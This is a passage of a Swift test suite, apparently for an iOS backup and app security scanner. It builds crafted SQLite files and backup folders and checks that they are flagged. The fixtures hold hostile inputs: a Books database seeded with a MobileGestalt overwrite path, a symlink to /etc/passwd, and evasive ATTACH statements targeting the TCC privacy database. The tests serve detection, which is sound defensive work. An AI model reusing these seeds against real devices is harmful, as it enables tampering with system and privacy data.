            "CREATE TABLE t (s TEXT);",
            "INSERT INTO t VALUES ('ATTACH ''local_cache.db'' COLLATE nocase AS cache_db;');"
        ])
        XCTAssertTrue(ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: benignCollateData, location: "benign_collate.sqlite").isEmpty)

        let overflowSessionJSON = """
        {"timestamp":"2026-12-22T00:00:00Z","findings":[],"riskBreakdown":{"HIGH_RISK":9223372036854775807,"SAFE":1}}
        """
        let dec = JSONDecoder()
        dec.dateDecodingStrategy = .iso8601
        let satSession = try dec.decode(ScanSession.self, from: Data(overflowSessionJSON.utf8))
        XCTAssertEqual(satSession.totalApps, Int.max)
        XCTAssertEqual(satSession.overallPosture, .highRisk)

        var deepDict1: [String: Any] = ["leaf": true]
        var deepDict2: [String: Any] = ["leaf": false]
        for _ in 0..<200 {
            deepDict1 = ["nest": deepDict1]
            deepDict2 = ["nest": deepDict2]
        }
        let mergedDeep = CSBlobParser.mergeEntitlementDictionaries(deepDict1, deepDict2)
        XCTAssertFalse(mergedDeep.isEmpty)

        // 6e. Directory containing only a non-IPA `.docx` ZIP produces valid non-empty JSON report via `wqguard-cli scan --out`
        let docsOnlyDir = makeTempURL("DocsOnlyDir")
        try FileManager.default.createDirectory(at: docsOnlyDir, withIntermediateDirectories: true)
        var emptyZip = Data([0x50, 0x4B, 0x05, 0x06])
        emptyZip.append(Data(repeating: 0, count: 18))
        try emptyZip.write(to: docsOnlyDir.appendingPathComponent("notes.docx"))
        let outReportURL = makeTempURL("docs_report.json")
        let docsCLI = try await runCLIInProcess(["scan", docsOnlyDir.path, "--format", "json", "--out", outReportURL.path])
        XCTAssertEqual(docsCLI.code, 0)
        let writtenReport = try Data(contentsOf: outReportURL)
        XCTAssertNotNil(try JSONSerialization.jsonObject(with: writtenReport))

        // 6f. Genuine Apple Books `BLDatabaseManager.sqlite` (`ZSTAGINGPATH` under `/private/var/containers/Shared/SystemGroup/<UUID>/Documents/BLDownloadQueue/...`
        // + `Z_METADATA` mentioning `com.apple.bookassetd`) in an iPhone backup stays `.safe`, whereas WAL-split uncommitted `BookRestore` rows
        // (`SHA1(domain-relPath)` + `SHA1(domain-relPath-wal)`), symlink `Manifest.db-wal`, spaceless `COLLATE"nocase"AS`, and `ATTACH?AS` all flag `.highRisk`!
        let appleBooksBackup = makeTempURL("GenuineAppleBooksBackup")
        try FileManager.default.createDirectory(at: appleBooksBackup, withIntermediateDirectories: true)
        try statusPlist.write(to: appleBooksBackup.appendingPathComponent("Status.plist"))
        let booksDomain = "SysContainerDomain-com.apple.bookassetd"
        let booksRel = "Documents/BLDatabaseManager.sqlite"
        let booksMainHash = Insecure.SHA1.hash(data: Data("\(booksDomain)-\(booksRel)".utf8)).map { String(format: "%02x", $0) }.joined()
        let booksWalHash = Insecure.SHA1.hash(data: Data("\(booksDomain)-\(booksRel)-wal".utf8)).map { String(format: "%02x", $0) }.joined()

        let abManifestURL = appleBooksBackup.appendingPathComponent("Manifest.db")
        _ = try buildRealSQLiteDatabase(at: abManifestURL, statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('\(booksMainHash)', '\(booksDomain)', '\(booksRel)', 1, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('\(booksWalHash)', '\(booksDomain)', '\(booksRel)-wal', 1, X'62706c6973743030');"
        ])
        let mainShard = appleBooksBackup.appendingPathComponent(String(booksMainHash.prefix(2)))
        try FileManager.default.createDirectory(at: mainShard, withIntermediateDirectories: true)
        let abMainDB = mainShard.appendingPathComponent(booksMainHash)
        _ = try buildRealSQLiteDatabase(at: abMainDB, statements: [
            "CREATE TABLE ZBLDOWNLOADINFO (Z_PK INTEGER PRIMARY KEY, ZLOCALPATH VARCHAR, ZSTAGINGPATH VARCHAR);",
            "CREATE TABLE Z_METADATA (Z_VERSION INT, Z_PLIST TEXT);",
            "INSERT INTO Z_METADATA VALUES (1, 'com.apple.bookassetd BLDatabaseManager.sqlite');",
            "INSERT INTO ZBLDOWNLOADINFO VALUES (1, '/private/var/mobile/Media/Books/Purchases/12345.epub', '/private/var/containers/Shared/SystemGroup/AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE/Documents/BLDownloadQueue/12345');"
        ])
        let cleanABBackupFinding = try SecurityPipeline.shared.scanAnyTarget(at: appleBooksBackup)
        XCTAssertEqual(cleanABBackupFinding.riskTier, .safe, "Genuine Apple Books ZSTAGINGPATH in backup must be .safe: \(cleanABBackupFinding.indicators)")

        // Add hashed WAL sidecar (`booksWalHash`) holding an uncommitted `MobileGestalt` overwrite path -> must correlate with `booksMainHash` and flag `BookRestore:WeaponizedSQLiteSeed`!
        let walShard = appleBooksBackup.appendingPathComponent(String(booksWalHash.prefix(2)))
        try FileManager.default.createDirectory(at: walShard, withIntermediateDirectories: true)
        var booksSidecarWAL = Data([0x37, 0x7F, 0x06, 0x82])
        booksSidecarWAL.append(Data(repeating: 0, count: 28))
        booksSidecarWAL.append(Data("/private/var/containers/Shared/SystemGroup/AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE/Library/Caches/com.apple.MobileGestalt.plist\0".utf8))
        try booksSidecarWAL.write(to: walShard.appendingPathComponent(booksWalHash))
        let walSplitBackupFinding = try SecurityPipeline.shared.scanAnyTarget(at: appleBooksBackup)
        XCTAssertEqual(walSplitBackupFinding.riskTier, .highRisk)
        XCTAssertTrue(walSplitBackupFinding.indicators.contains { $0.signature == "BookRestore:WeaponizedSQLiteSeed" })

        // Directory rows with empty `relativePath == ""` in `Manifest.db` must NOT misalign `(domain, relativePath)` extraction for custom non-default WAL-split paths
        let customDirRowBackup = makeTempURL("CustomDirRowBackup")
        try FileManager.default.createDirectory(at: customDirRowBackup, withIntermediateDirectories: true)
        try statusPlist.write(to: customDirRowBackup.appendingPathComponent("Status.plist"))
        let customRel = "Documents/SubQueue/CustomBooks.sqlite"
        let customMainHash = Insecure.SHA1.hash(data: Data("\(booksDomain)-\(customRel)".utf8)).map { String(format: "%02x", $0) }.joined()
        let customWalHash = Insecure.SHA1.hash(data: Data("\(booksDomain)-\(customRel)-wal".utf8)).map { String(format: "%02x", $0) }.joined()
        _ = try buildRealSQLiteDatabase(at: customDirRowBackup.appendingPathComponent("Manifest.db"), statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);",
            "INSERT INTO Files VALUES ('d1', 'HomeDomain', '', 2, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('d2', '\(booksDomain)', '', 2, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('\(customMainHash)', '\(booksDomain)', '\(customRel)', 1, X'62706c6973743030');",
            "INSERT INTO Files VALUES ('\(customWalHash)', '\(booksDomain)', '\(customRel)-wal', 1, X'62706c6973743030');"
        ])
        let customMainShard = customDirRowBackup.appendingPathComponent(String(customMainHash.prefix(2)))
        let customWalShard = customDirRowBackup.appendingPathComponent(String(customWalHash.prefix(2)))
        try FileManager.default.createDirectory(at: customMainShard, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: customWalShard, withIntermediateDirectories: true)
        _ = try buildRealSQLiteDatabase(at: customMainShard.appendingPathComponent(customMainHash), statements: [
            "CREATE TABLE ZBLDOWNLOADINFO (Z_PK INTEGER PRIMARY KEY, ZLOCALPATH VARCHAR);"
        ])
        try booksSidecarWAL.write(to: customWalShard.appendingPathComponent(customWalHash))
        let customDirRowFinding = try SecurityPipeline.shared.scanAnyTarget(at: customDirRowBackup)
        XCTAssertEqual(customDirRowFinding.riskTier, .highRisk, "Empty relativePath directory rows must not misalign Manifest.db WAL correlation")
        XCTAssertTrue(customDirRowFinding.indicators.contains { $0.signature == "BookRestore:WeaponizedSQLiteSeed" })

        // Dual-schema BookRestore DB (`ZBLDOWNLOADINFO` + `ZBKLIBRARYASSET`) must enforce `.libraryAsset` rules independently of `.downloadQueue` staging exemptions
        let dualSchemaBookURL = makeTempURL("dual_schema_books.sqlite")
        let dualSchemaData = try buildRealSQLiteDatabase(at: dualSchemaBookURL, statements: [
            "CREATE TABLE ZBLDOWNLOADINFO (Z_PK INTEGER PRIMARY KEY, ZLOCALPATH VARCHAR, ZSTAGINGPATH VARCHAR);",
            "CREATE TABLE ZBKLIBRARYASSET (Z_PK INTEGER PRIMARY KEY, ZPATH VARCHAR, ZASSETURL VARCHAR);",
            "INSERT INTO ZBKLIBRARYASSET VALUES (1, '/private/var/containers/Shared/SystemGroup/AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE/Documents/BLDownloadQueue/hijack.plist', 'file:///etc/passwd');"
        ])
        let dualSchemaInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: dualSchemaData, location: "dual_schema_books.sqlite")
        XCTAssertTrue(dualSchemaInds.contains { $0.signature == "BookRestore:WeaponizedSQLiteSeed" })

        // Symlink `Manifest.db-wal` inside a MobileBackup directory must throw `zipSlipDetected`
        let symWalBackup = makeTempURL("SymlinkWalBackup")
        try FileManager.default.createDirectory(at: symWalBackup, withIntermediateDirectories: true)
        try statusPlist.write(to: symWalBackup.appendingPathComponent("Status.plist"))
        _ = try buildRealSQLiteDatabase(at: symWalBackup.appendingPathComponent("Manifest.db"), statements: [
            "CREATE TABLE Files (fileID TEXT PRIMARY KEY, domain TEXT, relativePath TEXT, flags INTEGER, file BLOB);"
        ])
        _ = Darwin.symlink("/etc/passwd", symWalBackup.appendingPathComponent("Manifest.db-wal").path)
        XCTAssertThrowsError(try SecurityPipeline.shared.scanAnyTarget(at: symWalBackup))

        // Spaceless `COLLATE"nocase"AS` and `ATTACH?AS` + nested `/* outer /* inner` cross-chunk block comment stitcher
        for lexVariant in [
            "ATTACH '/var/db/TCC/TCC.db'COLLATE\"nocase\"AS x;",
            "ATTACH?AS x;"
        ] {
            let lexURL = makeTempURL("lex_\(UUID().uuidString).sqlite")
            let lexData = try buildRealSQLiteDatabase(at: lexURL, statements: [
                "CREATE TABLE t (s TEXT);",
                "INSERT INTO t VALUES ('\(lexVariant.replacingOccurrences(of: "'", with: "''"))');"
            ])
            let lexInds = ExpandedThreatCatalog.evaluateSQLiteExploitPayload(data: lexData, location: "lex.sqlite")
            XCTAssertTrue(lexInds.contains { $0.signature == "CVE-2026-145459:SQLiteAttachEscape" }, "Missed lexer variant: \(lexVariant)")
        }

        var pendingPfx: String? = "ATTACH"
        var pendingElapsed = 0
        var stitchedRuns: [String] = []
        ExpandedThreatCatalog.stitchCrossChunkSQLBlockComments(
            rawRuns: ["*/ '/var/db/TCC/TCC.db' /* outer /* inner"],
            chunkByteCount: 100,
            pendingPrefix: &pendingPfx,
            pendingElapsedBytes: &pendingElapsed,
            into: &stitchedRuns
        )
        ExpandedThreatCatalog.stitchCrossChunkSQLBlockComments(
            rawRuns: ["*/ AS x;"],
            chunkByteCount: 100,
            pendingPrefix: &pendingPfx,
            pendingElapsedBytes: &pendingElapsed,
            into: &stitchedRuns
        )
        XCTAssertTrue(stitchedRuns.contains { $0.contains("ATTACH '/var/db/TCC/TCC.db'") && $0.contains("AS x;") })
    }
}
